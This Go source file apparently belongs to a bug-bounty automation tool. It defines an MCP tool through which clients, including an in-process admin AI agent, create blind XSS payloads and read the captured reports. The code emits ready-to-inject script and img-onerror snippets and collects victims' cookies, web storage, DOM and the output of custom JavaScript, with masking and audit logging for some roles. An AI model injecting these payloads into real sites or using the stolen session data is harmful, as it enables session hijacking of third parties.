package api

import (
	"fmt"
	"os"
	"regexp"
	"strings"

	"github.com/gin-gonic/gin"
	"github.com/h0tak88r/AutoAR/internal/db"
)

// ─────────────────────────────────────────────────────────────────────────────
// blind_xss MCP tool — the Blind XSS page over MCP.
//
// A report holds what fired in the victim's browser: cookies, localStorage,
// sessionStorage and custom-JS output are live session secrets of a third
// party. Admin tokens get them in full; member tokens get them masked (prefix
// and length). The role is decided by mcpHandle from the bearer token — never
// from tool arguments.
// ─────────────────────────────────────────────────────────────────────────────

var mcpBlindXSSTool = mcpTool{
	Name: "blind_xss",
	Description: "Blind XSS (the Blind XSS page), one tool by `action`: " +
		"list_payloads | create_payload (name, optional collect_dom/collect_cookies/collect_storage/collect_screenshot, allow_origins, deny_origins, dedup_on, custom_js) — returns the script URL and ready-to-inject snippets | " +
		"edit_payload (id, and any field of create_payload: what you leave out stays) | " +
		"toggle_payload (id: pause/resume) | delete_payload (id; also deletes its reports) | " +
		"list_reports (optional payload_id, limit, offset) | get_report (id: uri, origin, referer, user agent, IP, cookies, storage, DOM excerpt) | delete_report (id) | " +
		"list_callbacks (the callback addresses of hunts that were called, with their hits; waiting counts those nobody called yet). " +
		"Member tokens see cookies, storage and custom-JS output masked.",
	InputSchema: obj(map[string]any{
		"action":             strProp("list_payloads | create_payload | edit_payload | toggle_payload | delete_payload | list_reports | get_report | delete_report | list_callbacks"),
		"id":                 strProp("payload id (edit/toggle/delete_payload) or report id (get/delete_report)"),
		"confirm":            strProp("delete_payload, delete_report: the same id once more"),
		"payload_id":         strProp("list_reports: only this payload's reports"),
		"name":               strProp("create/edit_payload: a label, e.g. the target and field"),
		"collect_dom":        boolProp("create/edit_payload: capture the page HTML (default true)"),
		"collect_cookies":    boolProp("create/edit_payload: capture document.cookie (default true)"),
		"collect_storage":    boolProp("create/edit_payload: capture local/sessionStorage (default true)"),
		"collect_screenshot": boolProp("create/edit_payload: capture a screenshot (default false)"),
		"allow_origins":      map[string]any{"type": "array", "items": map[string]any{"type": "string"}, "description": "create/edit_payload: only accept fires from origins containing one of these"},
		"deny_origins":       map[string]any{"type": "array", "items": map[string]any{"type": "string"}, "description": "create/edit_payload: ignore fires from origins containing one of these"},
		"dedup_on":           map[string]any{"type": "array", "items": map[string]any{"type": "string"}, "description": "create/edit_payload: uri | ip | cookies | referer | user_agent | origin (default uri)"},
		"custom_js":          strProp("create/edit_payload: extra JS run in the victim page; its return value is stored as `extra`"),
		"limit":              intProp("list_reports: page size (default 25, max 100)"),
		"offset":             intProp("list_reports: skip this many"),
	}, "action"),
}

func init() {
	mcpTools = append(mcpTools, mcpBlindXSSTool)
	mcpMemberTools["blind_xss"] = true
	mcpRoleTools["blind_xss"] = mcpBlindXSS
}

const mcpBXSSDOMMax = 20000

var mcpBXSSIDRe = regexp.MustCompile(`^[A-Za-z0-9-]{1,64}$`)

// mcpBaseURL is the public origin payload URLs are built on, from the MCP
// request itself (Caddy forwards Host and X-Forwarded-Proto).
func mcpBaseURL(c *gin.Context) string {
	if c == nil || c.Request == nil || c.Request.Host == "" {
		return strings.TrimRight(os.Getenv("AUTOAR_PUBLIC_URL"), "/")
	}
	scheme := "https"
	if c.Request.TLS == nil && !strings.HasPrefix(c.GetHeader("X-Forwarded-Proto"), "https") {
		scheme = "http"
	}
	return scheme + "://" + c.Request.Host
}

// mcpMaskCaptured masks a captured secret for member tokens.
func mcpMaskCaptured(v string) string {
	if v == "" {
		return ""
	}
	r := []rune(v)
	if len(r) <= 4 {
		return fmt.Sprintf("••••(%d chars, masked for member tokens)", len(r))
	}
	return fmt.Sprintf("%s…(%d chars, masked for member tokens)", string(r[:4]), len(r))
}

func mcpBXSSPayloadView(p db.BlindXSSPayload, base string) map[string]any {
	src := "/bxss/p/" + p.ID
	if base != "" {
		src = base + src
	}
	return map[string]any{
		"id": p.ID, "name": p.Name, "paused": p.Paused, "fire_count": p.FireCount,
		"collect":       map[string]bool{"dom": p.CollectDOM, "cookies": p.CollectCookies, "storage": p.CollectStorage, "screenshot": p.CollectScreenshot},
		"allow_origins": p.AllowOrigins, "deny_origins": p.DenyOrigins, "dedup_on": p.DedupOn,
		"has_custom_js": p.CustomJS != "", "created_at": p.CreatedAt,
		"script_url": src,
		"snippets": []string{
			`"><script src="` + src + `"></script>`,
			`<script src="` + src + `"></script>`,
			`"><img src=x onerror="var s=document.createElement('script');s.src='` + src + `';document.body.appendChild(s)">`,
		},
	}
}

func mcpBXSSReportView(r db.BlindXSSReport, role string, full bool) map[string]any {
	secret := func(v string) string {
		if role == mcpRoleAdmin {
			return v
		}
		return mcpMaskCaptured(v)
	}
	out := map[string]any{
		"id": r.ID, "payload_id": r.PayloadID, "payload_name": r.PayloadName,
		"uri": r.URI, "origin": r.Origin, "ip": r.IP, "is_duplicate": r.IsDuplicate,
		"created_at": r.CreatedAt, "has_screenshot": r.Screenshot != "",
	}
	if !full {
		out["has_cookies"] = r.Cookies != ""
		return out
	}
	out["referer"] = r.Referer
	out["user_agent"] = r.UserAgent
	out["cookies"] = secret(r.Cookies)
	out["local_storage"] = secret(r.LocalStorage)
	out["session_storage"] = secret(r.SessionStorage)
	out["extra"] = secret(r.Extra)
	dom := r.DOM
	if rr := []rune(dom); len(rr) > mcpBXSSDOMMax {
		dom = string(rr[:mcpBXSSDOMMax]) + fmt.Sprintf("\n…(DOM truncated, %d chars total — full copy on the Blind XSS page)", len(rr))
	}
	out["dom"] = dom
	if role != mcpRoleAdmin {
		out["masked"] = "cookies, local_storage, session_storage and extra are masked for member tokens"
	}
	return out
}

// mcpBlindXSS runs the blind_xss tool for role. Only mcpHandle (bearer-derived
// role) and the in-process admin AI agent call it.
func mcpBlindXSS(role, actor, base string, args map[string]any) map[string]any {
	getStr := func(k string) string { s, _ := args[k].(string); return strings.TrimSpace(s) }
	getInt := func(k string, def int) int {
		if f, ok := args[k].(float64); ok {
			return int(f)
		}
		return def
	}
	getBool := func(k string, def bool) bool {
		if b, ok := args[k].(bool); ok {
			return b
		}
		return def
	}
	getStrs := func(k string) []string {
		raw, _ := args[k].([]any)
		var out []string
		for _, x := range raw {
			if s, ok := x.(string); ok && strings.TrimSpace(s) != "" && len(out) < 50 {
				out = append(out, strings.TrimSpace(s))
			}
		}
		return out
	}
	id := getStr("id")
	needID := func() error {
		if !mcpBXSSIDRe.MatchString(id) {
			return fmt.Errorf("a valid id is required")
		}
		return nil
	}

	switch act := strings.ToLower(getStr("action")); act {
	case "list_payloads":
		ps, err := db.ListBlindXSSPayloads()
		if err != nil {
			return mcpErr(err)
		}
		out := make([]map[string]any, 0, len(ps))
		for _, p := range ps {
			out = append(out, mcpBXSSPayloadView(p, base))
		}
		return mcpText(mcpJSON(map[string]any{"payloads": out}))

	case "create_payload", "edit_payload":
		p := db.BlindXSSPayload{Name: "Untitled", CollectDOM: true, CollectCookies: true, CollectStorage: true}
		if act == "edit_payload" {
			if err := needID(); err != nil {
				return mcpErr(err)
			}
			old, found, err := db.GetBlindXSSPayload(id)
			if err != nil || !found {
				return mcpErr(fmt.Errorf("payload %s not found", id))
			}
			p = old
		}
		if name := []rune(strings.Join(strings.Fields(getStr("name")), " ")); len(name) > 0 {
			p.Name = string(name[:min(len(name), 120)])
		}
		for k, field := range map[string]*bool{"collect_dom": &p.CollectDOM, "collect_cookies": &p.CollectCookies,
			"collect_storage": &p.CollectStorage, "collect_screenshot": &p.CollectScreenshot} {
			*field = getBool(k, *field)
		}
		for k, field := range map[string]*[]string{"allow_origins": &p.AllowOrigins, "deny_origins": &p.DenyOrigins, "dedup_on": &p.DedupOn} {
			if args[k] != nil {
				*field = getStrs(k)
			}
		}
		if len(p.DedupOn) == 0 {
			p.DedupOn = []string{"uri"}
		}
		if args["custom_js"] != nil {
			p.CustomJS = getStr("custom_js")
		}
		if len(p.CustomJS) > 20000 {
			return mcpErr(fmt.Errorf("custom_js is limited to 20000 characters"))
		}
		if err := db.SaveBlindXSSPayload(&p); err != nil {
			return mcpErr(err)
		}
		if act == "edit_payload" {
			auditActor(actor, "bxss.payload.edit", p.ID, p.Name)
			return mcpText(mcpJSON(map[string]any{"payload": mcpBXSSPayloadView(p, base)}))
		}
		auditActor(actor, "bxss.payload.create", p.ID, p.Name)
		return mcpText(mcpJSON(map[string]any{"created": mcpBXSSPayloadView(p, base)}))

	case "toggle_payload":
		if err := needID(); err != nil {
			return mcpErr(err)
		}
		p, found, err := db.GetBlindXSSPayload(id)
		if err != nil || !found {
			return mcpErr(fmt.Errorf("payload %s not found", id))
		}
		p.Paused = !p.Paused
		if err := db.SaveBlindXSSPayload(&p); err != nil {
			return mcpErr(err)
		}
		auditActor(actor, "bxss.payload.toggle", p.ID, fmt.Sprintf("paused=%v", p.Paused))
		return mcpText(mcpJSON(map[string]any{"payload": mcpBXSSPayloadView(p, base)}))

	case "delete_payload":
		if err := needID(); err != nil {
			return mcpErr(err)
		}
		if _, found, err := db.GetBlindXSSPayload(id); err != nil || !found {
			return mcpErr(fmt.Errorf("payload %s not found", id))
		}
		if err := mcpSaidTwice(args, id, "deleting a payload and its reports"); err != nil {
			return mcpErr(err)
		}
		_ = db.DeleteBlindXSSReportsByPayload(id)
		if err := db.DeleteBlindXSSPayload(id); err != nil {
			return mcpErr(err)
		}
		auditActor(actor, "bxss.payload.delete", id, "")
		return mcpText("payload " + id + " and its reports deleted")

	case "list_reports":
		limit := getInt("limit", 25)
		if limit <= 0 || limit > 100 {
			limit = 25
		}
		offset := getInt("offset", 0)
		if offset < 0 {
			offset = 0
		}
		pid := getStr("payload_id")
		if pid != "" && !mcpBXSSIDRe.MatchString(pid) {
			return mcpErr(fmt.Errorf("invalid payload_id"))
		}
		rs, total, err := db.ListBlindXSSReports(pid, limit, offset)
		if err != nil {
			return mcpErr(err)
		}
		out := make([]map[string]any, 0, len(rs))
		for _, r := range rs {
			out = append(out, mcpBXSSReportView(r, role, false))
		}
		return mcpText(mcpJSON(map[string]any{"reports": out, "total": total, "limit": limit, "offset": offset}))

	case "get_report":
		if err := needID(); err != nil {
			return mcpErr(err)
		}
		r, found, err := db.GetBlindXSSReport(id)
		if err != nil || !found {
			return mcpErr(fmt.Errorf("report %s not found", id))
		}
		if role == mcpRoleAdmin {
			auditActor(actor, "bxss.report.read", id, "unmasked")
		}
		return mcpText(mcpJSON(mcpBXSSReportView(r, role, true)))

	case "delete_report":
		if err := needID(); err != nil {
			return mcpErr(err)
		}
		if _, found, err := db.GetBlindXSSReport(id); err != nil || !found {
			return mcpErr(fmt.Errorf("report %s not found", id))
		}
		if err := mcpSaidTwice(args, id, "deleting a report"); err != nil {
			return mcpErr(err)
		}
		if err := db.DeleteBlindXSSReport(id); err != nil {
			return mcpErr(err)
		}
		auditActor(actor, "bxss.report.delete", id, "")
		return mcpText("report " + id + " deleted")

	case "list_callbacks":
		return mcpPageText(role, apiListHuntCallbacks, mcpPageCall{Actor: actor})

	default:
		return mcpErr(fmt.Errorf("action must be one of list_payloads, create_payload, edit_payload, toggle_payload, delete_payload, list_reports, get_report, delete_report, list_callbacks"))
	}
}
